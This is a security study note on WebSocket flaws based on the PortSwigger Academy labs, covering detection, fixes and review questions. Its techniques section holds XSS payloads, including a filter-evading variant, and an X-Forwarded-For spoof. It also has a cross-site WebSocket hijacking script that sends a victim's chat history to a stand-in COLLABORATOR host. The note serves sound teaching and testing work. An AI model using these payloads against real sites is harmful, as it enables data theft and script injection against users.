# WebSockets

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *WebSockets*

Placeholders: `TARGET` is the vulnerable site and `COLLABORATOR` is your Burp Collaborator domain.

## Description

A WebSocket is a connection that stays open and lets the browser and the server send messages at any time. It starts with an HTTP request (**handshake**) and then changes protocol.

```http
GET /chat HTTP/1.1
Host: TARGET
Connection: keep-alive, Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Cookie: session=SESSION
```

The server answers `101 Switching Protocols`. `Sec-WebSocket-Key` **is not a security token**: it only avoids errors with proxies.

| Where the fault is | Examples |
| --- | --- |
| In the messages | XSS, SQL injection, XXE, access control: the same as in HTTP |
| In the handshake | Trust in headers such as `X-Forwarded-For`, badly handled sessions |
| In the origin | **Cross-site WebSocket hijacking** (CSWSH): CSRF on the handshake |

CSWSH is worse than normal CSRF: the attacker can also **read** the replies.

## How to detect it

1. Use the application and look at **Proxy > WebSockets history**.
2. Send a message to Repeater and change it. Test the same payloads as in HTTP. For blind ones, use Collaborator.
3. Compare what you type with what is sent. If `<` leaves as `&lt;`, only the client is filtering.
4. Look at the handshake in HTTP history:

| Observation | Meaning |
| --- | --- |
| Only a session cookie, no token | Possible CSWSH |
| `Origin: https://example.com` is accepted | The origin is not checked |
| The cookie is `SameSite=None` | It is sent from other sites |
| You are blocked by IP | Try `X-Forwarded-For` |

## How to fix or prevent it

1. Use `wss://`.
2. Write the endpoint's URL in the code, without user data.
3. Protect the handshake against CSRF, with a token and by checking `Origin`.
4. Treat messages as untrusted **in both directions**.

Vulnerable:

```javascript
wss.on('connection', (ws, req) => {
  const user = sessionFromCookie(req.headers.cookie);
  ws.on('message', m => broadcast(m.toString()));
});
```

Fixed:

```javascript
const server = new WebSocketServer({
  port: 8080,
  verifyClient: ({ origin, req }) =>
    origin === 'https://app.example.com' &&
    Boolean(sessionFromCookie(req.headers.cookie)) &&
    validCsrf(req)
});
server.on('connection', ws => {
  ws.on('message', m => broadcast(escapeHtml(m.toString())));
});
```

## Techniques and payloads

### 1. Change a message

**When:** the client encodes or validates before sending.

Intercept the message in Proxy, or use Repeater, and write the payload unencoded:

```json
{"message":"<img src=1 onerror='alert(1)'>"}
```

Lab: Manipulating WebSocket messages to exploit vulnerabilities (Apprentice)

### 2. Change the handshake

**When:** the server cuts the connection and blocks your IP after detecting a payload.

In Repeater, click the pencil next to the URL, choose to clone or reconnect, and add to the handshake:

```text
X-Forwarded-For: 1.1.1.1
```

Then avoid the filter with capital letters and backticks:

```html
<img src=1 oNeRrOr=alert`1`>
```

Lab: Manipulating the WebSocket handshake to exploit vulnerabilities (Practitioner)

### 3. Cross-site WebSocket hijacking

**When:** the handshake relies only on cookies.

**Identify:** find out which message returns private data. For example, a `LOAD_HISTORY` message may return the previous chat.

```html
<script>
var ws = new WebSocket('wss://TARGET/chat');
ws.onopen = () => ws.send("LOAD_HISTORY");
ws.onmessage = e => fetch('https://COLLABORATOR', {method:'POST', mode:'no-cors', body:e.data});
</script>
```

If the cookie is `SameSite=Strict` or `Lax`, you need to launch it from the same site, for example through XSS in a sibling subdomain. See the [CSRF note](csrf.md).

Lab: Cross-site WebSocket hijacking (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Test it from the terminal

```bash
websocat -H='Origin: https://example.com' -H='Cookie: session=SESSION' wss://TARGET/chat
```

If it connects and returns private data, the origin is not checked. Confirm it later in a browser, which is the one that applies `SameSite`.

### Authorization in each message

Authentication is often done only when connecting. Check whether:

- You can subscribe to another user's channel by changing an identifier.
- The connection continues after logging out or losing permissions.
- A normal user can send messages reserved for administrators.

### Libraries

| Library | What to check |
| --- | --- |
| Socket.IO | It also uses HTTP (`/socket.io/?EIO=4&transport=polling`), where CORS applies |
| SignalR | `/negotiate` endpoint and token in the URL |
| GraphQL subscriptions | `connection_init` may accept no token |
| STOMP | `SUBSCRIBE` to other destinations, such as `/topic/*` |

### Tokens in the URL

As the browser's API does not allow headers, many sites put the token in the query string (`wss://TARGET/ws?token=...`). It may end up in logs.

### Limits

Rate limits usually apply to HTTP requests, not messages. A WebSocket login or code check may allow brute force.

### Avoiding false positives

Accepting any `Origin` matters only if the connection has a session by cookies **and** gives access to private data or actions.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why is cross-site WebSocket hijacking worse than ordinary CSRF?</summary>

The attacker's page keeps the connection open, so it can send messages and read the replies. Ordinary CSRF only sends.

</details>

<details>
<summary>The <code>Origin</code> header can be forged. Why is checking it a valid defence?</summary>

The threat is a page in the victim's browser, and scripts there cannot change `Origin`. An attacker with their own client can forge it, but does not have the victim's cookies.

</details>

<details>
<summary>Do the same-origin policy and CORS protect the handshake?</summary>

No. The browser allows a WebSocket connection to another origin without a preflight and without checking CORS headers. The server has to validate `Origin` or a token. `SameSite` cookies help, but not against sibling subdomains.

</details>

<details>
<summary>The handshake is authenticated correctly. What can still be missing?</summary>

Authorization in each message. A user may subscribe to another user's channel, call administrator actions, or keep the connection after logging out or losing a role. The server must check each operation, and close the connection when the session ends.

</details>

## References

- [OAST: out-of-band application security testing](https://portswigger.net/blog/oast-out-of-band-application-security-testing)
